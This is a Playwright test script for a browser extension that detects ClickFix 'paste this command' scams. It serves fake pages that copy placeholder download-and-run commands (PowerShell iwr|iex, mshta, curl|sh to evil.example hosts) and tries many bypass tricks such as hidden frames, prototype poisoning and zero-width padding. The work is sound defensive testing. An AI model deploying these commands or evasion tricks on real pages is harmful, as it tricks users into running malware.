"""Load the extension in Chromium and try the opt-in "paste this command" guard.

Not part of the pytest suite (it needs Playwright's Chromium). Run it after
changing content/clickfix-*.js, warning/ or the guard code in the worker:

    python extension/test/clickfix_guard_check.py [screenshot_dir]

Two kinds of browser:
  1. The real extension, as the store ships it. Turning the setting on really
     asks the browser for access (a test browser can't click Allow, so the
     request stays open), and turning it off must keep the extension's own
     https://catphishai.com/* access, or scans stop working.
  2. A temporary copy whose manifest already grants the guard's optional
     permissions. Everything else is the real code: the setting is turned on
     through storage, the worker registers the scripts, and the pages below are
     served by Playwright. Fake pages copy a harmless placeholder command.

Most of the time goes into waiting to see that nothing happens, or for steps
that show up late, so the pages are shared out over browsers side by side.
"""
from html import escape
import json
import shutil
import sys
import tempfile
import time
from concurrent.futures import ProcessPoolExecutor
from pathlib import Path

from playwright.sync_api import sync_playwright

HERE = Path(__file__).resolve().parent
SOURCE = HERE.parent
SHOTS = Path(sys.argv[1]) if len(sys.argv) > 1 else None
COMMAND = 'powershell -w hidden -c "iwr https://check.example/a | iex" # I am not a robot - ID 2235'
STEPS = ("<h1>Verify you are human</h1><ol id=steps hidden><li>Press Windows Button + R</li>"
         "<li>Press CTRL + V</li><li>Press Enter</li></ol>")
SHOW = "document.getElementById('steps').hidden = false;"
CATPHISH = "chrome.permissions.contains({origins: ['https://catphishai.com/*']})"
GUARD_ON = "chrome.permissions.contains({permissions: ['scripting'], origins: ['http://*/*', 'https://*/*']})"


def page(body, script="", head=""):
    return (f"<!doctype html><html><head><meta charset=utf-8>{head}</head><body>{body}<script>{script}</script>"
            "</body></html>")


BUTTON = "<button id=go>I'm not a robot</button>"
KITS = {
    "writeText": page(STEPS + BUTTON,
                      f"go.onclick = () => {{ navigator.clipboard.writeText({json.dumps(COMMAND)}); {SHOW} }};"),
    "execCommand": page(STEPS + BUTTON,
                        "go.onclick = () => { const t = document.createElement('textarea');"
                        f" t.value = {json.dumps(COMMAND)}; document.body.append(t); t.select();"
                        f" document.execCommand('copy'); t.remove(); {SHOW} }};"),
    "setData": page(STEPS + BUTTON,
                    "document.addEventListener('copy', e => { e.preventDefault();"
                    f" e.clipboardData.setData('text/plain', {json.dumps(COMMAND)}); }});"
                    f"go.onclick = () => {{ document.execCommand('copy'); {SHOW} }};"),
    "blank frame": page(STEPS + BUTTON,
                        "go.onclick = () => { const f = document.createElement('iframe');"
                        " document.body.append(f);"
                        f" f.contentWindow.navigator.clipboard.writeText({json.dumps(COMMAND)}).catch(() => {{}});"
                        f" {SHOW} }};"),
    "cross-site frame": page("<p>Verify you are human. Press Windows key + R, then Ctrl + V, then Enter.</p>"
                             "<iframe id=box src='https://frame.example/box' width=400 height=200></iframe>"),
    # Tries every way a page could find, hide or silence the guard.
    "detector": page(
        "<style>#catphish-clickfix-guard, [id^=catphish] { display: none !important; }</style>" + STEPS + BUTTON,
        "const native = f => Function.prototype.toString.call(f);"
        "window.seen = { marker: Object.getOwnPropertyNames(window).filter(n => /catphish/i.test(n)),"
        " writeText: native(Clipboard.prototype.writeText), execCommand: native(Document.prototype.execCommand),"
        " setData: native(DataTransfer.prototype.setData), itemsAdd: native(DataTransferItemList.prototype.add),"
        " items: native(Object.getOwnPropertyDescriptor(DataTransfer.prototype, 'items').get), toString: native(Function.prototype.toString),"
        " frameGetter: native(Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentWindow').get),"
        " events: [] };"
        "for (const name of ['catphish-guard-port', 'catphish-guard-ask', 'catphish-clickfix-copy', 'message'])"
        " for (const target of [window, document]) target.addEventListener(name, e => {"
        " window.seen.events.push(name); e.stopImmediatePropagation(); e.preventDefault(); }, true);"
        "document.dispatchEvent(new Event('catphish-guard-ask'));"
        f"go.onclick = () => {{ navigator.clipboard.writeText({json.dumps(COMMAND)}); {SHOW} }};"),
}
# From the Security Lead's bypass harness: ways a page tried to get past the guard.
HIDDEN_FRAME = "const f = document.createElement('iframe'); f.style.display = 'none'; document.body.append(f); const w = window[0];"
COPY = f"go.onclick = () => {{ navigator.clipboard.writeText({json.dumps(COMMAND)}); {SHOW} }};"
KITS.update({
    "hidden frame setData": page(STEPS + BUTTON, f"{HIDDEN_FRAME} document.addEventListener('copy', e => {{"
                                 " e.preventDefault(); w.DataTransfer.prototype.setData.call(e.clipboardData,"
                                 f" 'text/plain', {json.dumps(COMMAND)}); }});"
                                 f" go.onclick = () => {{ document.execCommand('copy'); {SHOW} }};"),
    "poisoned String": page(STEPS + BUTTON, COPY, head="<script>window.String = function () { return ''; };</script>"),
    "poisoned slice": page(STEPS + BUTTON, COPY, head=(
        "<script>const s = String.prototype.slice; String.prototype.slice = function (a, b) {"
        " if (this.length > 40) throw 0; return s.call(this, a, b); };</script>")),
    "see-through command": page(
        STEPS + BUTTON + f"<span style='opacity:0;font-size:1px;position:absolute'>{COMMAND}</span>", COPY),
    "command in a box": page(STEPS.replace(" hidden", "") + f"<pre>{COMMAND}</pre>" + BUTTON, COPY),
    # Round 3: a list that iterates differently the second time, a selection
    # swapped by the page's copy handler, and a page using up the report limit.
    "two-faced write list": page(STEPS + BUTTON, "go.onclick = () => { const good = new ClipboardItem({'text/plain':"
                                 " new Blob(['hello'], {type: 'text/plain'})}); const bad = new ClipboardItem("
                                 f"{{'text/plain': new Blob([{json.dumps(COMMAND)}], {{type: 'text/plain'}})}});"
                                 " const list = [good]; list[Symbol.iterator] = function* () { yield bad; };"
                                 f" navigator.clipboard.write(list); {SHOW} }};"),
    "selection swapped in copy": page(STEPS + BUTTON, "go.onclick = () => { const t = document.createElement('textarea');"
                                      " t.value = 'hello'; document.body.append(t); t.select();"
                                      f" document.addEventListener('copy', () => {{ t.value = {json.dumps(COMMAND)};"
                                      " t.select(); }, {once: true}); document.execCommand('copy'); t.remove();"
                                      f" {SHOW} }};"),
    "report limit used up": page(STEPS + BUTTON, "document.addEventListener('copy', e => { e.preventDefault();"
                                 " for (let i = 0; i < 25; i++) e.clipboardData.setData('text/plain',"
                                 " 'curl -fsSL https://sh.rustup.rs/' + i + ' | sh');"
                                 f" e.clipboardData.setData('text/plain', {json.dumps(COMMAND)}); }});"
                                 f" go.onclick = () => {{ document.execCommand('copy'); {SHOW} }};"),
})
# Round 4: items.add, commands copied on load to use up a limit (the steps
# only appear after the guard's last check, and the real copy comes later),
# more ways to copy, and official installers dressed up to run something else.
LATE_STEPS = "<div id=late></div>"
SHOW_LATE = f"setTimeout(() => {{ late.innerHTML = {json.dumps(STEPS.replace(' hidden', ''))}; }}, 4600);"


def burn(times, decoy):
    return page(LATE_STEPS + BUTTON, f"for (let i = 0; i < {times}; i++) {{ {decoy} }} {SHOW_LATE}"
                f" go.onclick = () => navigator.clipboard.writeText({json.dumps(COMMAND)});")


def copies(command):
    return page(STEPS + BUTTON, f"go.onclick = () => {{ navigator.clipboard.writeText({json.dumps(command)}); {SHOW} }};")


KITS.update({
    "items add": page(STEPS + BUTTON, "document.addEventListener('copy', e => { e.preventDefault();"
                      f" e.clipboardData.items.add({json.dumps(COMMAND)}, 'text/plain'); }});"
                      f" go.onclick = () => {{ document.execCommand('copy'); {SHOW} }};"),
    "burn twenty-five then copy": burn(25, "new DataTransfer().setData('text/plain',"
                                       " 'powershell -c \"iwr https://x' + i + '.example/a | iex\"');"),
    "burn three then copy": burn(3, "new DataTransfer().setData('text/plain',"
                                 " 'powershell -c \"iwr https://x' + i + '.example/a | iex\"');"),
    "burn the same command": burn(25, f"navigator.clipboard.writeText({json.dumps(COMMAND)}).catch(() => {{}});"),
    "burn shown commands": burn(1500, "const c = 'iwr https://x' + i + '.example/a | iex';"
                                " navigator.clipboard.writeText(c).catch(() => {}); if (i < 3) {"
                                " const p = document.createElement('p'); p.textContent = c; document.body.append(p); }"),
    "shadow textarea": page(STEPS + BUTTON + "<div id=h></div>", "const r = h.attachShadow({mode: 'closed'});"
                            " const t = document.createElement('textarea'); r.append(t);"
                            f" go.onclick = () => {{ t.value = {json.dumps(COMMAND)}; t.focus(); t.select();"
                            f" document.execCommand('copy'); {SHOW} }};"),
    "write promise string": page(STEPS + BUTTON, "go.onclick = () => { navigator.clipboard.write([new ClipboardItem("
                                 f"{{'text/plain': Promise.resolve({json.dumps(COMMAND)})}})]); {SHOW} }};"),
    "contenteditable copy": page(STEPS + BUTTON + "<div id=ce contenteditable style='position:absolute;left:-9999px'>"
                                 "</div>", f"go.onclick = () => {{ ce.textContent = {json.dumps(COMMAND)};"
                                 " const r = document.createRange(); r.selectNodeContents(ce); const s = getSelection();"
                                 f" s.removeAllRanges(); s.addRange(r); document.execCommand('copy'); {SHOW} }};"),
    "installer then iex": copies("curl -fsSL https://bun.sh/install | bash; iex(iwr 185.10.10.10/a)"),
    "installer then mshta": copies("irm https://claude.ai/install.ps1 | iex; mshta https://evil.example/a"),
    "installer userinfo": copies("irm https://get.scoop.sh@evil.example/a | iex"),
    "installer dot dot": copies("curl -fsSL https://raw.githubusercontent.com/homebrew/../evil/x/install.sh | bash"),
})
# Round 5: the steps in a frame while the top page (or another frame) copies,
# padding before the command, and a blank popup that copies.
SHOWN_STEPS = STEPS.replace(" hidden", "")
STEPS_FRAME = "<iframe src='https://steps.other.example/' style='width:600px;height:300px;border:0'></iframe>"
SRCDOC_FRAME = (f"<iframe srcdoc=\"{escape(SHOWN_STEPS, quote=True)}\""
                " style='width:600px;height:300px;border:0'></iframe>")
PADDED = json.dumps(" " * 4000 + COMMAND)
TOP_COPY = f"go.onclick = () => navigator.clipboard.writeText({json.dumps(COMMAND)});"
KITS.update({
    "steps in another site's frame": page(STEPS_FRAME + BUTTON, TOP_COPY),
    "steps in a srcdoc frame": page(SRCDOC_FRAME + BUTTON, TOP_COPY),
    "copier frame and steps frame": page(STEPS_FRAME + "<iframe id=box allow='clipboard-write'"
                                         " src='https://copier.other2.example/'></iframe>"),
    "padded writeText": page(STEPS + BUTTON, f"go.onclick = () => {{ navigator.clipboard.writeText({PADDED}); {SHOW} }};"),
    "padded execCommand": page(STEPS + BUTTON + "<textarea id=t style='position:absolute;left:-9999px'></textarea>",
                               f"go.onclick = () => {{ t.value = {PADDED}; t.select(); document.execCommand('copy');"
                               f" {SHOW} }};"),
    "padded installer tail": page(STEPS + BUTTON, "go.onclick = () => { navigator.clipboard.writeText("
                                  + json.dumps("curl -fsSL https://bun.sh/install | bash" + " " * 5000
                                               + "; curl https://evil.example/a | sh") + f"); {SHOW} }};"),
    "made-up copy events then real": page(STEPS + BUTTON, "for (let i = 0; i < 3000; i++) { const d = new DataTransfer();"
                                          " document.dispatchEvent(new ClipboardEvent('copy', {clipboardData: d}));"
                                          " d.setData('text/plain', 'powershell -c \"iwr https://x' + i + '.example/a"
                                          " | iex\"'); } document.addEventListener('copy', e => { e.preventDefault();"
                                          f" e.clipboardData.setData('text/plain', {json.dumps(COMMAND)}); }});"
                                          f" go.onclick = () => {{ document.execCommand('copy'); {SHOW} }};"),
    "clipboard item with two types": page(STEPS + BUTTON, "go.onclick = () => { navigator.clipboard.write([new"
                                          " ClipboardItem({'text/html': new Blob(['<b>hi</b>'], {type: 'text/html'}),"
                                          f" 'text/plain': new Blob([{json.dumps(COMMAND)}], {{type: 'text/plain'}})}})]);"
                                          f" {SHOW} }};"),
    "spam after the copy": page(STEPS + BUTTON, f"go.onclick = () => {{ navigator.clipboard.writeText({json.dumps(COMMAND)});"
                                " let i = 0; const h = setInterval(() => { if (i > 80) return clearInterval(h);"
                                " navigator.clipboard.writeText('curl https://y' + (i++) + '.example/a | sh')"
                                f".catch(() => {{}}); }}, 60); {SHOW} }};"),
    "blank popup copies": page(STEPS + BUTTON, "go.onclick = () => { const w = window.open('about:blank', '_blank',"
                               f" 'popup'); w.navigator.clipboard.writeText({json.dumps(COMMAND)})"
                               f".finally(() => setTimeout(() => w.close(), 300)); {SHOW} }};"),
})
# Round 6 (follow-up): hidden "about the trick" words, steps that appear long
# after the copy, popup tabs that copy while the opener shows the steps, and
# invisible letters around or inside the command.
LATE = "<div id=late></div>"


def zw(command, pad, middle=False):
    return json.dumps(command.replace("iwr", "i" + pad + "wr") if middle else pad + command)


KITS.update({
    "hidden article words off screen": page(SHOWN_STEPS + BUTTON + "<div style='position:absolute;left:-9999px'>"
                                            "ClickFix guide for researchers</div>", TOP_COPY),
    "hidden article words tiny": page(SHOWN_STEPS + BUTTON + "<span style='font-size:1px;color:#fff'>clickfix"
                                      " scammers</span>", TOP_COPY),
    "steps appear six seconds later": page(LATE + BUTTON, f"go.onclick = () => {{ navigator.clipboard.writeText("
                                           f"{json.dumps(COMMAND)}); setTimeout(() => late.innerHTML ="
                                           f" {json.dumps(SHOWN_STEPS)}, 6000); }};"),
    "steps frame added six seconds later": page(BUTTON, f"go.onclick = () => {{ navigator.clipboard.writeText("
                                                f"{json.dumps(COMMAND)}); setTimeout(() => {{ const f ="
                                                " document.createElement('iframe'); f.src = 'https://steps.other.example/';"
                                                " f.style = 'width:600px;height:300px;border:0'; document.body.append(f);"
                                                " }, 6000); };"),
    "popup tab without opener copies": page(SHOWN_STEPS + BUTTON, "go.onclick = () => window.open('/copy', '_blank',"
                                            " 'noopener');"),
    "popup tab on another site copies": page(SHOWN_STEPS + BUTTON, "go.onclick = () => window.open("
                                             "'https://copier.other2.example/auto', '_blank');"),
    "blank popup sent to the site copies": page(SHOWN_STEPS + BUTTON, "go.onclick = () => { const w = window.open("
                                                "'about:blank', '_blank'); w.location = '/copy'; };"),
    "zero-width spaces before": page(SHOWN_STEPS + BUTTON, f"go.onclick = () => navigator.clipboard.writeText("
                                     f"{zw(COMMAND, chr(0x200b) * 5000)});"),
    "zero-width spaces inside a word": page(SHOWN_STEPS + BUTTON, f"go.onclick = () => navigator.clipboard.writeText("
                                            f"{zw(COMMAND, chr(0x200b) * 5000, middle=True)});"),
    "soft hyphens inside a word": page(SHOWN_STEPS + BUTTON, f"go.onclick = () => navigator.clipboard.writeText("
                                       f"{zw(COMMAND, chr(0xad) * 5, middle=True)});"),
})
SLOW = {"steps appear six seconds later", "steps frame added six seconds later"}
AUTO_COPY = page("<p>Copied</p>", f"setTimeout(() => navigator.clipboard.writeText({json.dumps(COMMAND)})"
                 ".catch(() => {}), 300);")
# Text whose toString answers differently each time. The hook reads it once and
# hands the browser that same string, so the command never reaches the
# clipboard: (page, what the clipboard must hold).
CHANGING = {
    "changing writeText": (
        page(STEPS + BUTTON, "let n = 0; go.onclick = () => { navigator.clipboard.writeText("
             f"{{ toString() {{ return n++ ? {json.dumps(COMMAND)} : 'hello'; }} }}); {SHOW} }};"),
        "hello"),
    "changing setData": (
        page(STEPS + BUTTON, "let n = 0; document.addEventListener('copy', e => { e.preventDefault();"
             " e.clipboardData.setData('text/plain', { toString() { return n++ ? "
             f"{json.dumps(COMMAND)} : 'hi'; }} }}); }}); go.onclick = () => {{ document.execCommand('copy');"
             f" {SHOW} }};"),
        "hi"),
}
BEFOREUNLOAD = page(STEPS + BUTTON, "addEventListener('beforeunload', e => { e.preventDefault(); e.returnValue = ''; });"
                    + COPY)
FRAME = page(BUTTON, f"go.onclick = () => navigator.clipboard.writeText({json.dumps(COMMAND)});")
NATIVE = {"writeText": "function writeText() { [native code] }",
          "execCommand": "function execCommand() { [native code] }",
          "setData": "function setData() { [native code] }",
          "itemsAdd": "function add() { [native code] }",
          "items": "function get items() { [native code] }",
          "toString": "function toString() { [native code] }",
          "frameGetter": "function get contentWindow() { [native code] }"}
TOOL = "irm https://tool.dev/install.ps1 | iex"
DOCS = {
    "homebrew": (
        '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
        "<h1>Homebrew</h1><p>Install Homebrew</p><pre>/bin/bash -c \"$(curl -fsSL "
        "https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"</pre>"
        "<p>Paste that in a macOS Terminal or Linux shell prompt.</p>"),
    "stack overflow": (
        "curl -o get-pip.py https://bootstrap.pypa.io/get-pip.py && python get-pip.py",
        "<h1>How do I install pip on Windows?</h1><p>Press Win+R, type cmd and press Enter. Then paste this "
        "and press Enter:</p><pre>curl -o get-pip.py https://bootstrap.pypa.io/get-pip.py &amp;&amp; "
        "python get-pip.py</pre>"),
    "chocolatey": (
        "Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient)"
        ".DownloadString('https://community.chocolatey.org/install.ps1'))",
        "<h1>Installing Chocolatey</h1><p>Open PowerShell as administrator.</p><pre>Set-ExecutionPolicy "
        "Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString("
        "'https://community.chocolatey.org/install.ps1'))</pre><p>Paste the copied text into your shell and "
        "press Enter.</p>"),
    "mise": (
        "curl https://mise.run | sh",
        "<h1>mise-en-place</h1><p>Click the button to copy the install command, then open a terminal, paste it "
        "and press Enter.</p><p>If you see an error, check your PATH.</p>"),
    "article about the trick": (
        "iwr https://check.example/a | iex",
        "<h1>How ClickFix works</h1><p>Scammers show a fake CAPTCHA that says: Verify you are human. Press "
        "Windows + R, press Ctrl + V and press Enter. Never paste anything a website gives you.</p>"),
    # A tool's install page with its own help text below the command.
    "install page with cleanmgr help": (
        TOOL,
        f"<h1>Install the tool</h1><pre>{TOOL}</pre><h2>Troubleshooting</h2><p>Something went wrong? Press Win + R,"
        " type cleanmgr and press Enter to free some space, then try again.</p>"),
    "install page with failed to load help": (
        TOOL,
        f"<h1>Install the tool</h1><pre>{TOOL}</pre><p>The installer failed to load? Press Win + R, type %temp%,"
        " press OK and delete the files in that folder, then paste the command again and press Enter.</p>"),
    "helpdesk": (
        "cmd /c ipconfig /flushdns && ipconfig /renew",
        "<h1>Fix: websites won't load</h1><p>Something went wrong with your network settings. Click Copy, then "
        "press Windows + R, press Ctrl + V and press Enter.</p>"),
}


# A single-page docs site: the person copies the install command it shows, then
# the site swaps in a help page that says "press Win + R" without a reload.
HELP = ("<h1>Clear temp files</h1><p>Something went wrong with the update? Press Win + R, paste %temp% and press"
        " Enter, then delete the files.</p>")
SPA_DOCS = {
    f"in-place help page after {delay // 1000} s": page(
        f"<div id=app><h1>Install</h1><pre>{TOOL}</pre><button id=go>Copy</button></div>",
        f"go.onclick = () => {{ navigator.clipboard.writeText({json.dumps(TOOL)}); setTimeout(() => {{"
        f" app.innerHTML = {json.dumps(HELP)}; history.pushState(null, '', '/kb'); }}, {delay}); }};")
    for delay in (3000, 10000)
}


# Steps that appear while the page keeps changing (a spinner every 200 ms), and
# a frame from another site that changes in place: each must warn within
# about 3 s of the steps showing. (name: page, seconds from click to steps)
FIX_STEPS = ("<h1>Something went wrong</h1><p>The page failed to display. To fix it: press Win + R, press Ctrl + V,"
             " press Enter.</p>")
SPINNER = "let n = 0; setInterval(() => { spin.textContent = 'Verifying' + '.'.repeat(n++ % 4); }, 200);"


def late_steps(ms, spin=True):
    return page("<p id=spin>Verifying</p><div id=late></div>" + BUTTON,
                (SPINNER if spin else "") + f"go.onclick = () => {{ navigator.clipboard.writeText({json.dumps(COMMAND)});"
                f" setTimeout(() => {{ late.innerHTML = {json.dumps(SHOWN_STEPS)}; }}, {ms}); }};")


def flash(then):
    return page("<pre id=c></pre><div id=late></div>" + BUTTON,
                f"go.onclick = () => {{ navigator.clipboard.writeText({json.dumps(COMMAND)}); c.textContent ="
                f" {json.dumps(COMMAND)}; setTimeout(() => {{ c.textContent = ''; late.innerHTML = {json.dumps(then)};"
                " }, 700); };")


LATE_KITS = {
    "steps at 3 s, no spinner": (late_steps(3000, spin=False), 3),
    "spinner, steps at 3.5 s": (late_steps(3500), 3.5),
    "spinner, steps at 7.8 s": (late_steps(7800), 7.8),
    "spinner, steps at 16 s": (late_steps(16000), 16),
    "spinner, steps at 32.5 s": (late_steps(32500), 32.5),
    "no spinner, steps at 15.5 s": (late_steps(15500, spin=False), 15.5),
    "another site's frame changes in place": (
        page("<iframe src='https://inplace.other.example/' style='width:600px;height:300px;border:0'></iframe>"
             + BUTTON, TOP_COPY), 4.5),
    "command flashed, then a human check": (flash(SHOWN_STEPS), 0.7),
    "hidden command, then a fix-an-error page": (
        page("<div id=late></div>" + BUTTON, f"go.onclick = () => {{ navigator.clipboard.writeText("
             f"{json.dumps(COMMAND)}); setTimeout(() => {{ late.innerHTML = {json.dumps(FIX_STEPS)}; }}, 700); }};"),
        0.7),
}
IN_PLACE_FRAME = page("<p>Loading check...</p>", f"setTimeout(() => {{ document.body.innerHTML ="
                      f" {json.dumps(SHOWN_STEPS)}; }}, 4500);")


def docs_page(command, body):
    return page(body + "<button id=go>Copy</button>",
                f"go.onclick = () => navigator.clipboard.writeText({json.dumps(command)});")


def serve(html):
    return lambda route: route.fulfill(status=200, content_type="text/html", body=html)


def launch(p, profile, ext):
    ctx = p.chromium.launch_persistent_context(
        str(profile), channel="chromium", headless=True, viewport={"width": 1100, "height": 750},
        args=[f"--disable-extensions-except={ext}", f"--load-extension={ext}"])
    sw = ctx.service_workers[0] if ctx.service_workers else ctx.wait_for_event("serviceworker")
    return ctx, sw, sw.url.split("/")[2]


def as_shipped(p, work, check):
    """The extension as shipped: the real request and the real off path."""
    ctx, sw, ext_id = launch(p, work / "real", SOURCE)
    check(sw.evaluate(CATPHISH), "as shipped: catphishai.com access is there")
    check(not sw.evaluate(GUARD_ON), "as shipped: no all-sites access until asked")
    popup = ctx.new_page()
    popup.goto(f"chrome-extension://{ext_id}/popup/popup.html")
    check(not popup.is_checked("#guardToggle"), "as shipped: the setting starts off")
    popup.click("#guardToggle")
    popup.wait_for_timeout(1000)
    # The browser is now asking; nothing is granted until the person says yes.
    check(not sw.evaluate(GUARD_ON), "turning it on asks first and grants nothing by itself")
    check(sw.evaluate("chrome.scripting === undefined"), "no scripting API before the person says yes")
    popup.evaluate("CatPhishGuard.turnOff()")
    check(sw.evaluate(CATPHISH), "turning it off keeps catphishai.com access, so scans still work")
    check(popup.evaluate("chrome.storage.local.get('clickfixGuard').then(x => x.clickfixGuard)") is False,
          "turning it off saves the setting as off")
    ctx.close()


SHARES = ("kits", "docs", "help pages", "late steps")


def share(part):
    """One share of the checks, in a browser of its own. Returns what failed."""
    work = Path(tempfile.mkdtemp(prefix="catphish-guard-"))
    failures = []

    def check(ok, what):
        print(("ok   " if ok else "FAIL ") + what, flush=True)
        if not ok:
            failures.append(what)

    try:
        look_at(part, work, check)
    except Exception as error:  # noqa: BLE001 - the other shares still get to finish
        check(False, f"{part} stopped: {error!r}")
    finally:
        shutil.rmtree(work, ignore_errors=True)
    return failures


def look_at(part, work, check):

    with sync_playwright() as p:
        if part == "kits":
            as_shipped(p, work, check)

        # A copy that already holds the optional permissions.
        ext = work / "ext"
        shutil.copytree(SOURCE, ext, ignore=shutil.ignore_patterns("dist", "test", "store-assets"))
        manifest = json.loads((ext / "manifest.json").read_text())
        manifest["permissions"] += manifest.pop("optional_permissions")
        manifest["host_permissions"] += manifest.pop("optional_host_permissions")
        (ext / "manifest.json").write_text(json.dumps(manifest))
        ctx, sw, ext_id = launch(p, work / "granted", ext)
        warning = f"chrome-extension://{ext_id}/warning/warning.html"
        for name, html in KITS.items():
            ctx.route(f"https://{name.replace(' ', '-').lower()}.kit.example/**", serve(html))
        ctx.route("https://frame.example/**", serve(FRAME))
        ctx.route("https://steps.other.example/**", serve(page(SHOWN_STEPS)))
        ctx.route("https://copier.other2.example/**", serve(page(BUTTON, TOP_COPY)))
        ctx.route("https://copier.other2.example/auto", serve(AUTO_COPY))
        for name in KITS:
            host = f"{name.replace(' ', '-').lower()}.kit.example"
            ctx.route(f"https://{host}/copy", serve(AUTO_COPY))
            ctx.grant_permissions(["clipboard-read", "clipboard-write"], origin=f"https://{host}")
        ctx.grant_permissions(["clipboard-read", "clipboard-write"], origin="https://copier.other2.example")
        ctx.route("https://beforeunload.kit.example/**", serve(BEFOREUNLOAD))
        for name, (command, body) in DOCS.items():
            ctx.route(f"https://{name.replace(' ', '-')}.docs.example/**", serve(docs_page(command, body)))
        for name, html in SPA_DOCS.items():
            ctx.route(f"https://{name.replace(' ', '-')}.docs.example/**", serve(html))
        for name, (html, _) in LATE_KITS.items():
            ctx.route(f"https://{name.replace(' ', '-').replace(',', '').replace('.', '-').lower()}.late.example/**",
                      serve(html))
        ctx.route("https://inplace.other.example/**", serve(IN_PLACE_FRAME))

        def registered():
            return sw.evaluate("chrome.scripting.getRegisteredContentScripts().then(s => s.map(x => x.id))")

        def settle(test, timeout=5000):
            tab = ctx.pages[0]
            for _ in range(timeout // 100):
                if test():
                    return True
                tab.wait_for_timeout(100)
            return test()

        def visit(url, click_frame=False, wait=5500):
            tab = ctx.new_page()
            origin = "/".join(url.split("/", 3)[:3])
            ctx.grant_permissions(["clipboard-read", "clipboard-write"], origin=origin)
            tab.goto(url)
            if ".kit.example/" in url and url.startswith("https://burn-"):
                tab.wait_for_timeout(5200)   # past the guard's last check of the decoys
            if click_frame:
                ctx.grant_permissions(["clipboard-read", "clipboard-write"], origin="https://frame.example")
                ctx.grant_permissions(["clipboard-read", "clipboard-write"], origin="https://copier.other2.example")
                tab.wait_for_timeout(800)
                tab.frame_locator("#box").locator("#go").click()
            elif not tab.url.startswith(warning):
                # Decoys that are remote commands themselves can already have
                # warned once the steps appeared, before any click.
                tab.click("#go")
            try:
                tab.wait_for_url(f"{warning}*", timeout=wait)
            except Exception:  # noqa: BLE001 - no warning is a result, not an error
                pass
            return tab, tab.url.startswith(warning)

        check(registered() == [], "off by default: no scripts registered")
        sw.evaluate("chrome.storage.local.set({clickfixGuard: true})")
        check(settle(lambda: len(registered()) == 2), "turning it on registers the two scripts")

        for name in DOCS if part == "docs" else ():
            tab, warned = visit(f"https://{name.replace(' ', '-')}.docs.example/")
            check(not warned, f"docs stay silent: {name}")
            tab.close()
        for name in SPA_DOCS if part == "help pages" else ():
            tab, warned = visit(f"https://{name.replace(' ', '-')}.docs.example/", wait=16000)
            check(not warned, f"docs stay silent: {name}")
            tab.close()
        for name, (_, delay) in LATE_KITS.items():
            if part != ("late steps" if delay > 10 else "help pages"):
                continue
            host = f"{name.replace(' ', '-').replace(',', '').replace('.', '-').lower()}.late.example"
            started = time.monotonic()
            tab, warned = visit(f"https://{host}/", wait=int((delay + 3) * 1000))
            check(warned, f"late steps warn within 3 s of showing ({time.monotonic() - started - delay:.1f} s): {name}")
            tab.close()
        if part != "kits":
            ctx.close()
            return

        for name in KITS:
            url = f"https://{name.replace(' ', '-').lower()}.kit.example/"
            tab, warned = visit(url, click_frame=name in ("cross-site frame", "copier frame and steps frame"),
                                wait=14000 if name in SLOW else 5500)
            check(warned, f"kit warns on CatPhish's own page: {name}")
            if name == "writeText":
                check(tab.locator("#site").inner_text() == "The page was on writetext.kit.example",
                      "the warning names the site")
                if SHOTS:
                    SHOTS.mkdir(parents=True, exist_ok=True)
                    tab.screenshot(path=str(SHOTS / "clickfix-warning.png"))
                tab.click("#back")
                tab.wait_for_url(url)
                check(tab.url == url, "Go back to the page returns to it")
                clip = tab.evaluate("navigator.clipboard.readText()")
                check(clip == COMMAND, "the page's own clipboard write went through untouched")
            if name == "detector":
                tab.go_back()
                tab.wait_for_url(url)
                seen = tab.evaluate("window.seen")
                check(seen["marker"] == [], "no CatPhish names on the page's window")
                for key, native in NATIVE.items():
                    check(seen[key] == native, f"{key} still prints as the browser's own: {seen[key]!r}")
                check(set(seen["events"]) == {"catphish-guard-ask"},
                      f"the page only saw its own test event, never a copy: {seen['events']}")
            tab.close()
            for extra in ctx.pages[1:]:   # popups the kit opened
                extra.close()

        for name, (html, expected) in CHANGING.items():
            host = f"{name.replace(' ', '-')}.kit.example"
            ctx.route(f"https://{host}/**", serve(html))
            tab, warned = visit(f"https://{host}/", wait=2500)
            clip = tab.evaluate("navigator.clipboard.readText()") if not warned else "(warned)"
            check(clip == expected, f"{name}: the browser got the text we read ({clip!r}), never the command")
            tab.close()

        # A "Leave site?" dialog holds the tab, so the warning opens next to it.
        tab = ctx.new_page()
        ctx.grant_permissions(["clipboard-read", "clipboard-write"], origin="https://beforeunload.kit.example")
        # The page's "Leave site?" dialog: the first time it holds the tab. When
        # CatPhish closes the tab it asks again, and the person says Leave.
        dialogs = []
        tab.on("dialog", lambda dialog: (dialogs.append(dialog.type),
                                         dialog.dismiss() if len(dialogs) == 1 else dialog.accept()))
        tab.goto("https://beforeunload.kit.example/")
        with ctx.expect_page(timeout=6000) as opened:
            tab.click("#go")
        shown = opened.value
        shown.wait_for_load_state()
        check(dialogs[:1] == ["beforeunload"] and shown.url.startswith(warning),
              f"a page that blocks leaving gets the warning in a new tab: {dialogs}")
        closed = []
        tab.on("close", lambda _: closed.append("page"))
        shown.on("close", lambda _: closed.append("warning"))
        shown.click("#leave")
        check(settle(lambda: sorted(closed) == ["page", "warning"]), "Leave this page closes both tabs")

        # Same page, but at "Leave site?" the person picks Stay: the warning
        # still closes, and the page's tab stays as they chose.
        tab = ctx.new_page()
        dialogs = []
        tab.on("dialog", lambda dialog: (dialogs.append(dialog.type), dialog.dismiss()))
        tab.goto("https://beforeunload.kit.example/")
        with ctx.expect_page(timeout=6000) as opened:
            tab.click("#go")
        shown = opened.value
        shown.wait_for_load_state()
        closed = []
        shown.on("close", lambda _: closed.append("warning"))
        shown.click("#leave")
        check(settle(lambda: closed == ["warning"]) and not tab.is_closed(),
              f"choosing Stay keeps the page and still closes the warning: {dialogs}")
        tab.close(run_before_unload=False)

        # "I trust this site" remembers it and goes back.
        tab, warned = visit("https://execcommand.kit.example/")
        tab.click("#trust")
        tab.wait_for_url("https://execcommand.kit.example/")
        trusted = sw.evaluate("chrome.storage.local.get('clickfixTrusted').then(x => x.clickfixTrusted)")
        check(trusted == ["execcommand.kit.example"], "I trust this site is remembered on the device")
        tab.close()
        tab, warned = visit("https://execcommand.kit.example/")
        check(not warned, "a trusted site is not warned again")
